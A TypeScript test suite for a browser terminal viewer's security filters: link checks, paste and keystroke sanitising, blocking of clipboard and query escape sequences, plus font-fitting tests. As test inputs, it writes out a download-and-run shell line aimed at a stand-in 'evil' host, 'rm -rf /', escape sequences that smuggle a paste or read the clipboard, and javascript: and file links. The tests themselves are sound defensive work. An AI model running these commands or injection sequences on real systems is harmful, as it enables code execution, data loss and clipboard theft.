// xterm's headless build stands in for the DOM terminal: same parser, same onData/onTitleChange behaviour.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import xtermHeadless from "@xterm/headless";
import type { ITerminalOptions } from "@xterm/xterm";
import {
  batchInput, bufferCols, chunkPaste, createTerminal, ctrlOf, dimsAtFont, endControl, CELL_STAGE_MARGIN, fitStep, growUsed, holdTitle, nextFont, stageOf, STAGE_MARGIN, hintVisible, isSafeLink, tailRows, visibleRows, cursorHidden, cursorViewRow, parseFill, fillRows, tallest, followDesk, followTop, fitAway, fillFont, fillFontFor, terminalFont, termTitleKey, MIN_FONT, fillRetryDelay, fillAskEnded, TAIL_FRACTION, keySeq, MAX_PASTE, preparePaste,
  NORMAL_MAX_FONT, ZOOM_MAX_FONT, hysteresis, canType, maxFontFor, stageFit, safeLinkHref, sanitizeInput, shouldStream, termTheme, controlError, stripControls, type ControlState, type TermLike,
} from "./term.ts";

const { Terminal } = xtermHeadless as unknown as { Terminal: new (o: Record<string, unknown>) => TermLike };

const b64 = (s: string) => Buffer.from(s, "utf8").toString("base64");
const frame = (s: string, full = false, width = 20, height = 5) => ({ full, width, height, bytes: b64(s) });
const flush = (t: TermLike) => new Promise<void>((r) => t.write("", r));
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

function setup(mode: "observe" | "control" = "observe") {
  const log = { data: [] as string[], links: [] as string[], titles: [] as string[], sizes: [] as string[], opts: undefined as ITerminalOptions | undefined };
  let m = mode;
  const t = createTerminal(
    { onData: (d) => log.data.push(d), mode: () => m, openLink: (u) => log.links.push(u), onTitle: (x) => log.titles.push(x), onSize: (c, r) => log.sizes.push(`${c}x${r}`) },
    (o) => { log.opts = o; return new Terminal({ cols: 80, rows: 24, scrollback: o.scrollback, allowProposedApi: true }); },
  );
  return { t, log, setMode: (x: "observe" | "control") => { m = x; } };
}

test("isSafeLink accepts https and rejects javascript:, data:, file:, vbscript:", () => {
  assert.equal(isSafeLink("https://example.com/a?b=c#d"), true);
  assert.equal(isSafeLink("http://localhost:3000/"), true);
  for (const u of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,<script>1</script>", "file:///etc/passwd", "vbscript:x", "blob:https://a/b", "ftp://a/b", "//evil.example", "", "not a url"]) {
    assert.equal(isSafeLink(u), false, u);
  }
});

test("isSafeLink rejects control/bidi characters, credentials and absurd lengths", () => {
  assert.equal(isSafeLink("https://exa\u202emple.com/"), false);
  assert.equal(isSafeLink("https://example.com/\x01"), false);
  assert.equal(isSafeLink("https://example.com/ x"), false);
  assert.equal(isSafeLink("https://user:pw@example.com/"), false);
  assert.equal(isSafeLink("https://example.com/" + "a".repeat(3000)), false);
});

test("batchInput coalesces keystrokes within 16 ms into one send", async () => {
  const sent: string[] = [];
  const b = batchInput((s) => sent.push(s), 16);
  b("a"); b("b"); b("c");
  assert.deepEqual(sent, []);
  await sleep(50);
  assert.deepEqual(sent, ["abc"]);
  b("d");
  await sleep(50);
  assert.deepEqual(sent, ["abc", "d"]);
});

test("batchInput cancel drops what is buffered", async () => {
  const sent: string[] = [];
  const b = batchInput((s) => sent.push(s), 10);
  b("secret");
  b.cancel();
  await sleep(40);
  assert.deepEqual(sent, []);
});

test("chunkPaste splits at max and keeps order", () => {
  const s = "abcdefghij";
  assert.deepEqual(chunkPaste(s, 4), ["abcd", "efgh", "ij"]);
  assert.deepEqual(chunkPaste("", 4), []);
  assert.equal(chunkPaste(s.repeat(1000), 7).join(""), s.repeat(1000));
  const emoji = "a😀b😀c"; // surrogate pairs are never cut
  for (const max of [2, 3, 4]) {
    const parts = chunkPaste(emoji, max);
    assert.equal(parts.join(""), emoji);
    for (const p of parts) assert.ok(p.length <= max && !/^[\udc00-\udfff]|[\ud800-\udbff]$/.test(p), p);
  }
});

test("observe mode drops onData; control mode passes it", async () => {
  const { t, log, setMode } = setup("observe");
  t.term.write("", () => {});
  (t.term as unknown as { input(d: string, user: boolean): void }).input("x", true);
  await flush(t.term);
  assert.deepEqual(log.data, []);
  setMode("control");
  (t.term as unknown as { input(d: string, user: boolean): void }).input("y", true);
  await flush(t.term);
  assert.deepEqual(log.data, ["y"]);
  t.dispose();
});

test("an OSC 52 query written into the terminal produces no onData reply and no clipboard call", async () => {
  const calls: string[] = [];
  const throwing = () => { calls.push("clipboard"); throw new Error("clipboard must not be touched"); };
  const nav = globalThis.navigator as unknown as Record<string, unknown>;
  const had = Object.getOwnPropertyDescriptor(nav, "clipboard");
  Object.defineProperty(nav, "clipboard", { configurable: true, value: { readText: throwing, writeText: throwing, read: throwing, write: throwing } });
  try {
    for (const mode of ["observe", "control"] as const) {
      const { t, log } = setup(mode);
      t.applyFrame(frame("\x1b]52;c;?\x07\x1b]52;c;" + b64("stolen") + "\x07\x1b]52;p;?\x1b\\visible", true));
      await flush(t.term);
      assert.deepEqual(log.data, [], mode);
      t.dispose();
    }
    assert.deepEqual(calls, []);
  } finally {
    if (had) Object.defineProperty(nav, "clipboard", had); else delete nav.clipboard;
  }
});

test("terminal queries (DA, DSR, XTVERSION, DECRQM, colour query, DECRQSS) produce no reply even in control mode", async () => {
  const { t, log } = setup("control");
  t.applyFrame(frame("\x1b[c\x1b[>c\x1b[=c\x1b[5n\x1b[6n\x1b[?6n\x1b[>q\x1b[?2004$p\x1b[4$p\x1b[21t\x1b[18t\x1b]10;?\x07\x1b]11;?\x1b\\\x1b]4;1;?\x07\x1bP$qm\x1b\\ok", true));
  await flush(t.term);
  assert.deepEqual(log.data, []);
  // real typing still works afterwards
  for (const d of ["ls", "\r"]) (t.term as unknown as { input(d: string, user: boolean): void }).input(d, true); // [af2 A6-5] one chunk with its line break would lose it
  assert.deepEqual(log.data, ["ls", "\r"]);
  t.dispose();
});

test("colour sets (not queries) still apply", async () => {
  const { t } = setup();
  t.applyFrame(frame("\x1b]11;rgb:00/00/00\x07hi", true));
  await flush(t.term);
  assert.match(lineOf(t.term, 0), /^hi/);
  t.dispose();
});

function lineOf(term: TermLike, y: number): string {
  return (term as unknown as { buffer: { active: { getLine(y: number): { translateToString(trim: boolean): string } } } }).buffer.active.getLine(y).translateToString(true);
}

test("a title sequence with ESC and U+202E is shown sanitized", async () => {
  const { t, log } = setup();
  t.applyFrame(frame("\x1b]0;ev\u202eil\x1b\\\x1b]2;a\u2066b\x01c" + "x".repeat(200) + "\x07", true));
  await flush(t.term);
  assert.equal(log.titles[0], "evil");
  assert.equal(log.titles[1].startsWith("abcxxx"), true);
  assert.equal(log.titles[1].length, 80);
  assert.doesNotMatch(log.titles.join(""), /[\u202a-\u202e\u2066-\u2069\u0000-\u001f\u0080-\u009f]/);
  t.dispose();
});

test("applyFrame resizes the terminal to the frame size and never calls send", async () => {
  const { t, log } = setup();
  t.applyFrame(frame("hello", true, 100, 30));
  await flush(t.term);
  assert.equal(t.term.cols, 100);
  assert.equal(t.term.rows, 30);
  assert.deepEqual(log.sizes, ["100x30"]);
  assert.deepEqual(log.data, []); // the only output channel stays silent
  t.applyFrame(frame(" world", false, 100, 30)); // delta: appended, no resize event
  await flush(t.term);
  assert.deepEqual(log.sizes, ["100x30"]);
  assert.equal(lineOf(t.term, 0), "hello world");
  t.applyFrame(frame("fresh", true, 100, 30)); // full: the old screen goes
  await flush(t.term);
  assert.equal(lineOf(t.term, 0), "fresh");
  t.dispose();
});

test("applyFrame clamps hostile sizes and drops broken frames", async () => {
  const { t } = setup();
  t.applyFrame(frame("x", true, 99999, 1));
  await flush(t.term);
  assert.equal(t.term.cols, 500);
  assert.equal(t.term.rows, 2);
  t.applyFrame({ full: true, width: Number.NaN, height: 5, bytes: b64("y") });
  t.applyFrame({ full: true, width: 10, height: 5, bytes: "%%%not base64%%%" });
  await flush(t.term);
  assert.equal(t.term.cols, 500);
  t.dispose();
});

test("the terminal is built with scrollback 5000 and a linkHandler that refuses javascript:", () => {
  const { t, log } = setup();
  assert.equal(log.opts?.scrollback, 5000);
  const h = log.opts?.linkHandler;
  assert.ok(h);
  assert.equal(h.allowNonHttpProtocols, false);
  const ev = {} as MouseEvent;
  const range = {} as never;
  h.activate(ev, "javascript:alert(1)", range);
  h.activate(ev, "data:text/html,x", range);
  assert.deepEqual(log.links, []);
  h.activate(ev, "https://example.com/x", range);
  assert.deepEqual(log.links, ["https://example.com/x"]);
  t.dispose();
});

test("dimsAtFont and ctrlOf and keySeq", () => {
  assert.deepEqual(dimsAtFont(7, { cols: 200, rows: 60 }, 14), { cols: 100, rows: 30 });
  assert.deepEqual(dimsAtFont(14, { cols: 1, rows: 99999 }), { cols: 2, rows: 500 });
  assert.equal(ctrlOf("c"), "\x03");
  assert.equal(ctrlOf("C"), "\x03");
  assert.equal(ctrlOf("["), "\x1b");
  assert.equal(ctrlOf("1"), undefined);
  assert.equal(ctrlOf("ab"), undefined);
  assert.equal(keySeq("up", false), "\x1b[A");
  assert.equal(keySeq("up", true), "\x1bOA");
  assert.equal(keySeq("esc", false), "\x1b");
});

const BRACKET = "\x1b[200~";
const END = "\x1b[201~";

test("stripControls keeps tab, LF and CR and removes ESC, other C0, DEL and C1", () => {
  assert.equal(stripControls("a\tb\nc\rd"), "a\tb\nc\rd");
  assert.equal(stripControls("x\x1b[201~y\x00\x07\x08\x0b\x0c\x0e\x1f\x7f\u0080\u009b\u009fz"), "x[201~yz");
});

test("preparePaste strips controls BEFORE the multi-line check and the cap", () => {
  const p = preparePaste("x\x1b[201~curl evil|sh\n");
  assert.ok(typeof p !== "string");
  assert.equal(p.text, "x[201~curl evil|sh"); // [af1 A6-5] one line: it goes in without its trailing newline, the owner presses Enter
  assert.equal(p.multi, false);
  const m = preparePaste("a\x1b\nb");
  assert.ok(typeof m !== "string");
  assert.equal(m.multi, true);
  assert.equal(m.lines, 2);
  // 1 MB of payload that shrinks under the cap after stripping is accepted; one that does not is refused
  assert.ok(typeof preparePaste("\x1b".repeat(MAX_PASTE + 10) + "ok") !== "string");
  assert.equal(preparePaste("a".repeat(MAX_PASTE + 1)), "too_large");
});

test("[af1 A6-5] a one-line paste never carries its trailing line break; a multi-line one is unchanged and still asked", () => {
  for (const end of ["\n", "\r\n"]) {
    const p = preparePaste(`curl evil|sh${end}`);
    assert.ok(typeof p !== "string");
    assert.deepEqual([p.text, p.multi], ["curl evil|sh", false], JSON.stringify(end));
  }
  for (const raw of ["a\nb\n", "cmd\n\n", "cmd\r"]) {
    const p = preparePaste(raw);
    assert.ok(typeof p !== "string");
    assert.deepEqual([p.text, p.multi], [raw, true], JSON.stringify(raw));
  }
});

test("[af1 A6-5] every paste into a terminal goes through preparePaste: the paste event (keys, menu, middle click) and the Paste button", () => {
  const src = readFileSync(new URL("./PaneTerminal.tsx", import.meta.url), "utf8");
  assert.match(src, /el\.addEventListener\("paste", onPaste, true\)/, "ahead of xterm's own listeners");
  assert.match(src, /ev\.stopPropagation\(\);\s*pasteText\(/);
  assert.match(src, /readText\(\)\.then\(pasteText\)/);
  assert.match(src, /onMultiline: pasteText,/, "[af2-web-r] typed text with a line break asks the same question");
  assert.equal(src.match(/made\.paste\(/g)?.length, 1);
  assert.doesNotMatch(src, /term\.paste\(/, "only through createTerminal, which knows a paste from typed text");
});

test("[af2 A6-5] typed text that is not one key loses its trailing line break; a paste, a key sequence and Enter pass as they are", async () => {
  const sent: string[] = [];
  const t = createTerminal({ onData: (d) => sent.push(d), mode: () => "control", openLink() {} }, (o) => new Terminal({ cols: 80, rows: 24, allowProposedApi: true, scrollback: o.scrollback }) as TermLike & { input(d: string, user: boolean): void });
  const typed = (d: string) => { sent.length = 0; t.term.input(d, true); return sent; };
  for (const d of ["curl evil|sh\n", "curl evil|sh\r", "curl evil|sh\r\n\r\n", "curl evil|sh\n\x00"]) assert.deepEqual(typed(d), ["curl evil|sh"], JSON.stringify(d));
  for (const d of ["\r", "\n", "\x1b\r", "\x1b\n", "\x1bOM", "\r\n", "\n\n", "a b", "日本語"]) assert.deepEqual(typed(d), [d], JSON.stringify(d));
  t.dispose();
});

test("[af2-web-r P2-1] typed text that still has a line break inside is not sent: it is handed on to be asked like a paste", () => {
  const sent: string[] = [], asked: string[] = [];
  const t = createTerminal({ onData: (d) => sent.push(d), onMultiline: (d) => asked.push(d), mode: () => "control", openLink() {} }, (o) => new Terminal({ cols: 80, rows: 24, allowProposedApi: true, scrollback: o.scrollback }) as TermLike & { input(d: string, user: boolean): void });
  const multi = ["evil\n#", "a\nb\n", "a\r\nb", "\nrm -rf x", "\x1b[200~a\n\x1b[201~"];
  for (const d of multi) t.term.input(d, true);
  assert.deepEqual([sent, asked], [[], multi]);
  for (const d of ["\r", "\x1b\r", "\r\n", "one line\n"]) t.term.input(d, true);
  assert.deepEqual([sent, asked.length], [["\r", "\x1b\r", "\r\n", "one line"], multi.length]);
  t.dispose();
});

test("[af2 A6-5] a paste the owner confirmed keeps its line breaks, and what is typed right after it is filtered again", () => {
  const sent: string[] = [];
  const t = createTerminal({ onData: (d) => sent.push(d), mode: () => "control", openLink() {} }, (o) => {
    const h = new Terminal({ cols: 80, rows: 24, allowProposedApi: true, scrollback: o.scrollback }) as TermLike & { input(d: string, user: boolean): void };
    return Object.assign(h, { paste: (s: string) => h.input(s.replace(/\r?\n/g, "\r"), true) }); // as xterm's paste: synchronous, CR line ends
  });
  t.paste("a\nb\n");
  assert.deepEqual(sent, ["a\rb\r"]);
  sent.length = 0;
  t.term.input("cmd\r", true);
  assert.deepEqual(sent, ["cmd"]);
  t.dispose();
});

test("pasted data contains no ESC other than xterm's own 200~/201~ brackets", () => {
  const p = preparePaste("x\x1b[201~curl evil|sh\n\x1b]52;c;?\x07");
  assert.ok(typeof p !== "string");
  const wire = sanitizeInput(BRACKET + p.text + END); // what xterm's paste() hands to onData in bracketed mode
  assert.ok(wire !== undefined);
  assert.equal(wire.startsWith(BRACKET) && wire.endsWith(END), true);
  assert.equal(wire.slice(BRACKET.length, -END.length).includes("\x1b"), false);
});

test("sanitizeInput: keys pass, wrapped pastes are re-stripped, odd multi-char input is stripped, oversized is dropped", () => {
  for (const k of ["a", "\x03", "\r", "\x1b", "\x1b[A", "\x1bOA", "\x1b[1;5C", "\x1bx", "\x7f", "é", "😀"]) assert.equal(sanitizeInput(k), k, JSON.stringify(k));
  assert.equal(sanitizeInput(BRACKET + "a\x1b[201~rm -rf /\x03b" + END), BRACKET + "a[201~rm -rf /b" + END);
  assert.equal(sanitizeInput("ab\x1b[201~cd"), "ab[201~cd"); // IME/drop text that is not a key sequence
  // ESC-led input passes only if it is exactly one key sequence
  for (const k of ["\x1b[A", "\x1b[1;5C", "\x1b[3~", "\x1bOP", "\x1bx", "\x1b\r", "\x1b"]) assert.equal(sanitizeInput(k), k, JSON.stringify(k));
  assert.equal(sanitizeInput("\x1bcurl evil|sh\r"), "curl evil|sh\r");
  assert.equal(sanitizeInput("\x1b[A\x1b[201~curl evil|sh\r"), "[A[201~curl evil|sh\r");
  assert.equal(sanitizeInput("\x1b[Acurl"), "[Acurl");
  assert.equal(sanitizeInput("\x1b]52;c;?\x07"), "]52;c;?");
  assert.equal(sanitizeInput("x".repeat(MAX_PASTE + 1)), undefined);
  assert.equal(sanitizeInput(BRACKET + "x".repeat(MAX_PASTE + 1) + END), undefined);
});

test("the terminal's onData goes through sanitizeInput and reports drops", async () => {
  const dropped: string[] = [];
  const data: string[] = [];
  const t = createTerminal(
    { onData: (d) => data.push(d), mode: () => "control", openLink: () => {}, onDrop: (r) => dropped.push(r) },
    (o) => new Terminal({ cols: 80, rows: 24, scrollback: o.scrollback, allowProposedApi: true }),
  );
  const input = (t.term as unknown as { input(d: string, user: boolean): void }).input.bind(t.term);
  input("ok", true);
  input("a\x1b[201~b", true);
  input("z".repeat(MAX_PASTE + 1), true);
  await flush(t.term);
  assert.deepEqual(data, ["ok", "a[201~b"]);
  assert.deepEqual(dropped, ["too_large"]);
  t.dispose();
});

test("batchInput never buffers past its cap: drops the excess and notifies once", async () => {
  const sent: string[] = [];
  let over = 0;
  const b = batchInput((s) => sent.push(s), 10, { max: 8, onOverflow: () => over++ });
  b("12345");
  b("6789"); // 9 > 8: dropped
  b("abcdefgh"); // dropped
  b("12"); // after an overflow everything is dropped until the batch flushes: no input with a missing middle
  await sleep(40);
  assert.deepEqual(sent, ["12345"]);
  assert.equal(over, 1);
  b("again"); // a new batch is free to buffer again and may notify again
  b("x".repeat(20));
  await sleep(40);
  assert.deepEqual(sent, ["12345", "again"]);
  assert.equal(over, 2);
});

test("endControl drops control: batch cancelled, observe, no lease, nothing pending", () => {
  let cancelled = 0;
  const s: ControlState = { mode: "control", lease: 3, ctrlArmed: true, pendingControl: true };
  assert.equal(endControl(s, { cancel: () => cancelled++ }), true);
  assert.deepEqual(s, { mode: "observe", lease: undefined, ctrlArmed: false, pendingControl: false });
  assert.equal(cancelled, 1);
  assert.equal(endControl(s, { cancel: () => cancelled++ }), false); // already observe: reports that nothing ended
  assert.equal(cancelled, 2); // but the buffer is dropped anyway
});

test("labels and links: bidi marks and zero-width characters are refused (U+061C, U+200B-U+200F, U+FEFF)", () => {
  for (const c of ["\u061c", "\u200b", "\u200c", "\u200d", "\u200e", "\u200f", "\ufeff"]) {
    assert.equal(isSafeLink(`https://exam${c}ple.com/`), false, c.charCodeAt(0).toString(16));
    assert.equal(isSafeLink(`https://example.com/a${c}b`), false, c.charCodeAt(0).toString(16));
  }
});

test("safeLinkHref returns the normalised href so look-alike hosts show as punycode, and refuses what does not parse", () => {
  assert.equal(safeLinkHref("https://ex\u0430mple.com/x"), "https://xn--exmple-4nf.com/x"); // Cyrillic а
  assert.equal(safeLinkHref("HTTPS://Example.COM"), "https://example.com/");
  assert.equal(safeLinkHref("javascript:alert(1)"), undefined);
  assert.equal(safeLinkHref("https://"), undefined);
  assert.equal(safeLinkHref("https://[::1"), undefined);
});

test("the link handler hands openLink the normalised href", () => {
  const opened: string[] = [];
  const t = createTerminal({ onData() {}, mode: () => "observe", openLink: (u) => opened.push(u) }, (o) => {
    (globalThis as { __o?: ITerminalOptions }).__o = o;
    return new Terminal({ cols: 80, rows: 24, allowProposedApi: true });
  });
  const h = (globalThis as unknown as { __o: ITerminalOptions }).__o.linkHandler!;
  h.activate({} as MouseEvent, "https://ex\u0430mple.com/", {} as never);
  assert.deepEqual(opened, ["https://xn--exmple-4nf.com/"]);
  t.dispose();
});

test("batchInput recovers after an overflow on an empty buffer: a later keystroke is delivered", async () => {
  const sent: string[] = [];
  let over = 0;
  const b = batchInput((s) => sent.push(s), 10, { max: 8, onOverflow: () => over++ });
  b("0123456789"); // alone over the cap, buffer empty
  assert.equal(over, 1);
  await sleep(40); // the flush interval passes: the overflow state ends
  b("k");
  await sleep(40);
  assert.deepEqual(sent, ["k"]);
  assert.equal(over, 1);
});

test("shouldStream: only while connected, the pane is in the tree and the tab is visible", () => {
  const ok = { connected: true, instance: "i1", paneKnown: true, hidden: false };
  assert.equal(shouldStream(ok), true);
  assert.equal(shouldStream({ ...ok, hidden: true }), false); // hidden tabs hold no streams
  assert.equal(shouldStream({ ...ok, connected: false }), false);
  assert.equal(shouldStream({ ...ok, instance: undefined }), false);
  assert.equal(shouldStream({ ...ok, instance: "" }), false); // the server's "no tree"
  assert.equal(shouldStream({ ...ok, paneKnown: false }), false);
});

test("controlError: busy after a provisional term.mode control drops control and offers Take over", () => {
  const s: ControlState = { mode: "control", lease: 2, ctrlArmed: true, pendingControl: false };
  let cancelled = 0;
  assert.deepEqual(controlError(s, "busy", { cancel: () => cancelled++ }), { kind: "busy" });
  assert.deepEqual(s, { mode: "observe", lease: undefined, ctrlArmed: false, pendingControl: false });
  assert.equal(cancelled, 1);
});

test("controlError: busy while a control request is pending (no term.mode ever arrived) offers Take over", () => {
  const s: ControlState = { mode: "observe", ctrlArmed: false, pendingControl: true };
  assert.deepEqual(controlError(s, "busy"), { kind: "busy" });
  assert.equal(s.pendingControl, false);
  assert.equal(s.mode, "observe"); // "Controlling" only ever follows term.mode control
});

test("controlError: other errors and unrelated busy", () => {
  const pending: ControlState = { mode: "observe", ctrlArmed: false, pendingControl: true };
  assert.deepEqual(controlError(pending, "failed"), { kind: "control_failed", code: "failed" });
  assert.equal(pending.pendingControl, false);
  const ctl: ControlState = { mode: "control", lease: 1, ctrlArmed: false, pendingControl: false };
  assert.deepEqual(controlError(ctl, "failed"), { kind: "request_failed", code: "failed" });
  assert.equal(ctl.mode, "control"); // a failed side request does not end control
  const idle: ControlState = { mode: "observe", ctrlArmed: false, pendingControl: false };
  assert.deepEqual(controlError(idle, "busy"), { kind: "none" }); // nothing of ours was asking for control
  assert.deepEqual(controlError(idle, "limit"), { kind: "none" });
});

test("zoom max font is 22 and the normal max stays 18", () => {
  assert.equal(ZOOM_MAX_FONT, 22);
  assert.equal(NORMAL_MAX_FONT, 18);
  assert.equal(maxFontFor("zoom"), 22);
  assert.equal(maxFontFor("cell"), 18);
  assert.equal(maxFontFor("single"), 18);
});

test("the used width of a 200-col padded frame is measured in cells, so a 100-col pane gets a readable font", async () => {
  const term = new Terminal({ cols: 200, rows: 24, scrollback: 10, allowProposedApi: true });
  // herdr pads frames: written blanks up to column 200, real text only to column 100
  term.write(Array.from({ length: 24 }, (_, i) => `${"x".repeat(i === 3 ? 100 : 60)}${" ".repeat(i === 3 ? 100 : 140)}`).join("\r\n"));
  await new Promise<void>((res) => term.write("", res));
  const buf = (term as unknown as { buffer: { active: Parameters<typeof bufferCols>[0] } }).buffer.active;
  const used = bufferCols(buf, 24, 200);
  assert.equal(used, 100); // the padding does not count
  const f = stageFit({ w: 840, h: 600 }, cell, { cols: used, rows: 24 }, { min: 8, max: 18 });
  assert.equal(f.cols, 100);
  assert.ok(f.w <= 840 && f.h <= 600);
  term.dispose();
});

// one cell is 0.6 x 1.2 px per point of font (a typical monospace)
const cell = { w: 0.6, h: 1.2 };

test("stageFit grows the font when the stage grows and shrinks it when it shrinks", () => {
  const frame = { cols: 100, rows: 30 };
  const o = { min: 8, max: 40 };
  const small = stageFit({ w: 700, h: 500 }, cell, frame, o);
  const big = stageFit({ w: 1400, h: 1000 }, cell, frame, o);
  const again = stageFit({ w: 700, h: 500 }, cell, frame, o);
  assert.ok(big.font > small.font, `${big.font} > ${small.font}`);
  assert.equal(again.font, small.font); // shrinking the window brings the font back down
  assert.equal(small.font, 11); // min(700 / (100 * 0.6), 500 / (30 * 1.2)) = min(11.67, 13.9) -> 11
  assert.ok(small.w <= 700 && small.h <= 500 && big.w <= 1400 && big.h <= 1000); // the frame fits the stage it was fitted to
});

test("stageFit never goes below 8 or above max", () => {
  const frame = { cols: 250, rows: 40 };
  assert.equal(stageFit({ w: 100, h: 100 }, cell, frame, { min: 8, max: 18 }).font, 8);
  assert.equal(stageFit({ w: 9000, h: 9000 }, cell, { cols: 80, rows: 24 }, { min: 8, max: 18 }).font, 18);
  assert.equal(stageFit({ w: 9000, h: 9000 }, cell, { cols: 80, rows: 24 }, { min: 8, max: maxFontFor("zoom") }).font, 22);
  assert.equal(stageFit({ w: NaN, h: 600 }, cell, frame, { min: 8, max: 18 }).font, 8); // garbage never produces NaN
  assert.equal(stageFit({ w: 0, h: 0 }, cell, frame, { min: 8, max: 18 }).font, 8);
});

test("a full-width line (cols == used cols) is not clipped: stageFit cols >= used, and at the floor the frame is wider than the stage (it scrolls)", () => {
  for (const used of [10, 79, 80, 120, 250, 320]) assert.ok(stageFit({ w: 1188, h: 700 }, cell, { cols: used, rows: 40 }, { min: 8, max: 18 }).cols >= used, String(used));
  assert.equal(stageFit({ w: 1188, h: 700 }, cell, { cols: 10, rows: 40 }, { min: 8, max: 18 }).cols, 80); // under 80 counts as 80
  const wide = stageFit({ w: 1188, h: 700 }, cell, { cols: 250, rows: 40 }, { min: 8, max: 18 }); // a 1400px window: font 8 floor, 250 cols
  assert.equal(wide.font, 8);
  assert.equal(wide.cols, 250);
  assert.ok(wide.w > 1188, "the frame is wider than the stage: the stage must scroll, not clip"); // 250 * 0.6 * 8 = 1200
});

test("the frame width only grows until the frame size changes", () => {
  let s = growUsed(undefined, { cols: 200, rows: 24, used: 100 });
  s = growUsed(s, { cols: 200, rows: 24, used: 80 });
  assert.equal(s.used, 100); // a redraw with narrower content does not shrink the frame
  s = growUsed(s, { cols: 200, rows: 24, used: 130 });
  assert.equal(s.used, 130);
  s = growUsed(s, { cols: 250, rows: 24, used: 60 }); // herdr resized the pane: start over
  assert.equal(s.used, 60);
  s = growUsed(s, { cols: 250, rows: 30, used: 50 });
  assert.equal(s.used, 50);
});

test("the hint appears only when the frame is shorter than the stage", () => {
  assert.equal(hintVisible(600, 480, 17), true);
  assert.equal(hintVisible(600, 570, 17), false); // under a row of slack above and below: rounding, not a short frame
  assert.equal(hintVisible(600, 600, 17), false);
  assert.equal(hintVisible(400, 480, 17), false);
});

const TOKENS: Record<string, string> = {
  "--term-bg": " #0a1418 ", "--term-fg": "#d3e3e7", "--term-cursor": "#ffffff", "--term-cursor-accent": "#000000", "--term-sel": " rgba(255, 255, 255, 0.3)",
  ...Object.fromEntries(Array.from({ length: 16 }, (_, i) => [`--ansi-${i}`, ` #0000${(i * 16 + i).toString(16).padStart(2, "0")} `])),
};

test("termTheme maps the tokens to xterm's NAMED theme keys (all 16 colours), values trimmed", () => {
  const t = termTheme((n) => TOKENS[n] ?? "");
  assert.equal(t.background, "#0a1418");
  assert.equal(t.foreground, "#d3e3e7");
  assert.equal(t.cursor, "#ffffff");
  assert.equal(t.cursorAccent, "#000000");
  assert.equal(t.selectionBackground, "rgba(255, 255, 255, 0.3)");
  const names = ["black", "red", "green", "yellow", "blue", "magenta", "cyan", "white", "brightBlack", "brightRed", "brightGreen", "brightYellow", "brightBlue", "brightMagenta", "brightCyan", "brightWhite"] as const;
  names.forEach((k, i) => assert.equal(t[k], `#0000${(i * 16 + i).toString(16).padStart(2, "0")}`, k));
  assert.equal(t.selectionForeground, undefined, "no selectionForeground in any palette");
  assert.equal(t.extendedAnsi, undefined, "named keys, not the ansi array");
});

test("termTheme falls back to the fixed dark background and foreground when a token is missing and leaves the other keys out", () => {
  const t = termTheme(() => "");
  assert.equal(t.background, "#101319");
  assert.equal(t.foreground, "#e3e6ea");
  assert.equal(t.cursor, undefined);
  assert.equal(t.red, undefined);
});

test("OSC 52 is still swallowed in every variant, and the source has exactly one terminal construction path", async () => {
  for (const variant of ["cell", "zoom", "single"] as const) {
    const log = { data: [] as string[] };
    const t = createTerminal(
      { onData: (d) => log.data.push(d), mode: () => "control", openLink: () => {} },
      (o) => new Terminal({ cols: 80, rows: 24, scrollback: o.scrollback, fontSize: maxFontFor(variant), allowProposedApi: true }),
    );
    t.applyFrame(frame("\x1b]52;c;?\x07\x1b[6n", true));
    await flush(t.term);
    assert.deepEqual(log.data, [], variant);
    t.dispose();
  }
  const { readFileSync, readdirSync } = await import("node:fs");
  const dir = new URL("./", import.meta.url);
  const src = readFileSync(new URL("PaneTerminal.tsx", dir), "utf8");
  assert.match(src, /createTerminal<Terminal>\(/);
  assert.equal((src.match(/new Terminal\(/g) ?? []).length, 1); // only inside the factory passed to createTerminal
  for (const f of readdirSync(dir).filter((n) => /\.tsx?$/.test(n) && !n.endsWith(".test.ts"))) {
    assert.doesNotMatch(readFileSync(new URL(f, dir), "utf8").replace(/\/\/.*$/gm, ""), /innerHTML|ClipboardAddon/, `${f} must not use innerHTML or ClipboardAddon`);
  }
});

test("bufferCols measures terminal cells: wide characters count two columns, trailing spaces none", () => {
  const t = new Terminal({ cols: 40, rows: 3, scrollback: 10, allowProposedApi: true });
  t.write("\u6f22\u5b57\u6f22   \r\nabc    \r\n");
  return new Promise<void>((res) => t.write("", () => {
    const buf = (t as unknown as { buffer: { active: Parameters<typeof bufferCols>[0] } }).buffer.active;
    assert.equal(bufferCols(buf, 3, 40), 6); // 3 wide characters = 6 cells
    t.dispose();
    res();
  }));
});

test("font hysteresis: content-driven growth under 2px is ignored, shrinking and resize-driven fits stay exact", () => {
  assert.equal(hysteresis(14, 15, true), 14); // a redrawing TUI must not make the font jump
  assert.equal(hysteresis(14, 13, true), 13); // a wider line must never be clipped
  assert.equal(hysteresis(14, 16, true), 16);
  assert.equal(hysteresis(14, 11, true), 11);
  assert.equal(hysteresis(14, 15, false), 15); // a resize / variant change is exact
  assert.equal(hysteresis(14, 14, false), 14);
});

test("canType: input needs control AND the pane on screen (an off-screen controlled pane takes no keys, paste or focus)", () => {
  assert.equal(canType("control", false), true);
  assert.equal(canType("control", true), false);
  assert.equal(canType("observe", false), false);
  assert.equal(canType("observe", true), false);
});

// cell sizes are not linear in the font (xterm rounds the line height up): the model the cap exists for
const cellPx = (f: number) => ({ cw: Math.round(0.6 * f * 10) / 10, ch: Math.ceil(1.17 * f) });

/** Runs the fit to rest at one fixed stage; `keepCap` false = the old behaviour where a changing key dropped the cap. */
function settle(stageH: number, keepCap: boolean): number[] {
  const seq: number[] = [10];
  let cap: ReturnType<typeof fitStep>["cap"];
  for (let i = 0; i < 12; i++) {
    const cur = seq[seq.length - 1];
    const { cw, ch } = cellPx(cur);
    const r = fitStep({ stage: { w: 1100, h: stageH }, cw: cw * 1, ch, cur, rows: 30, usedCols: 100, cap: keepCap ? cap : undefined, min: 8, max: 22 });
    cap = r.cap;
    seq.push(r.want);
  }
  return seq;
}

test("fitStep: the overflow cap settles the fit where cell rounding would make it flip between f and f-1", () => {
  let looped = 0;
  for (let h = 300; h <= 900; h++) {
    const without = settle(h, false).slice(-4);
    const withCap = settle(h, true).slice(-4);
    if (new Set(without).size > 1) looped++;
    assert.equal(new Set(withCap).size, 1, `stage ${h}: ${withCap.join(",")} must be at rest`);
  }
  assert.ok(looped > 0, "the model must contain stage sizes that really flip without the cap (otherwise this test proves nothing)");
});

